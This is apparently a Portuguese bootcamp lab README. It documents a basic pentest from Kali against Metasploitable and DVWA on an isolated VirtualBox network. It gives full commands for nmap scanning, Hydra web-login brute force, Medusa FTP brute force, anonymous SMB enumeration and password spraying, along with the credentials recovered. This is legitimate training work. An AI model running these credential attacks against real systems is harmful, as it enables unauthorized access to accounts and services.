# BootcampSantanderCyberseguranca-BruteForceComMedusaNoKaliLinux
Prática de pentest básico, simular um brute force no MetaSpoitable com o Medusa pelo Kali Linux rodando em uma VM

Todas as imagens estão organizadas dentro da pasta images com todos os processos e os resultados.

## Básico
![IP Kali](images/ip-kali.webp)
![IP Metasploitable](images/ip-ms.webp)

Instalação e configuração do Metaspoitable e do Kali linux no Oracle Virtual Box em rede Host-Only.
Confirmação de que os dois estão na mesma rede pelo ifconfig 
- Kali: 192.168.56.102;
- Metaspoitable: 192.168.56.101;
Enumeração utilizando do nmap pelo shell do Kali no Metaspoitable revelando as portas abertas do metaspoitable.
```bash
sudo nmap -v -sS -T5 192.168.56.101 
```
![Resultado do nmap](images/nmap.webp)



## Brute Force Web com Hydra e word lists
Criação de Word Lists simples para usuários e senhas com credenciais comuns

![Wordlist de usuários](images/wordlist-users.webp)
![Wordlist de senhas](images/wordlist-password.webp)

Chequei o que era enviado no post dentro do /dvwa/login.php

![Página do DVWA](images/dvwa-webpage.webp)

Utilizei do hydra no módulo http-post-form pra dar brute force em /dvwa/login.php usando das word lists pass.txt e users.txt pelo shell do kali
```bash
hydra -L users.txt -P pass.txt 192.168.56.101 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

![Resultado do Hydra](images/bruteforce-httppost-hydra.png)

## Brute Force FTP com medusa
Utilizando das mesmas word lists users.txt e pass.txt usei do medusa no módulo ftp no ip do metasploitable e consegui pegar as credenciais de um usuário
```bash
sudo medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t6
```

![Resultado do brute force FTP](images/bruteforce-ftp-medusa.png)
## SMBclient com medusa
Enumeração para listar os compartilhamentos disponíveis no servidor em sessão nula no SMB do metasploitable que permite conexõs anonimas isso resulta em um login anônimo.
```bash
smbclient -L //192.168.56.101 -N
```

![Listagem em sessão anônima](images/listagem-sessaonula-enumeracao.webp)

Password spraying usando o medusa no módulo smbtn com a senha 'msfadmin' q estava nas word lists resulta na localização das credenciais de um usuário do compartilhamento de ADMIN$
```bash
sudo medusa -h 192.168.56.101 -U users.txt -p 'msfadmin' -M smbnt -t6
```

![Password spraying encontrado](images/passwordspraying-medusa.webp)

Com isso, colocando o -U e utilizando das credenciais coletadas na última etapa utilizei do -L novamente para listar os compartilhamentos com credenciais de admin
```bash
smbclient -L //192.168.56.101 -U 'msfadmin'
```

![Listagem autenticada](images/listagem-adm-credencial-do-password-spraying.webp)
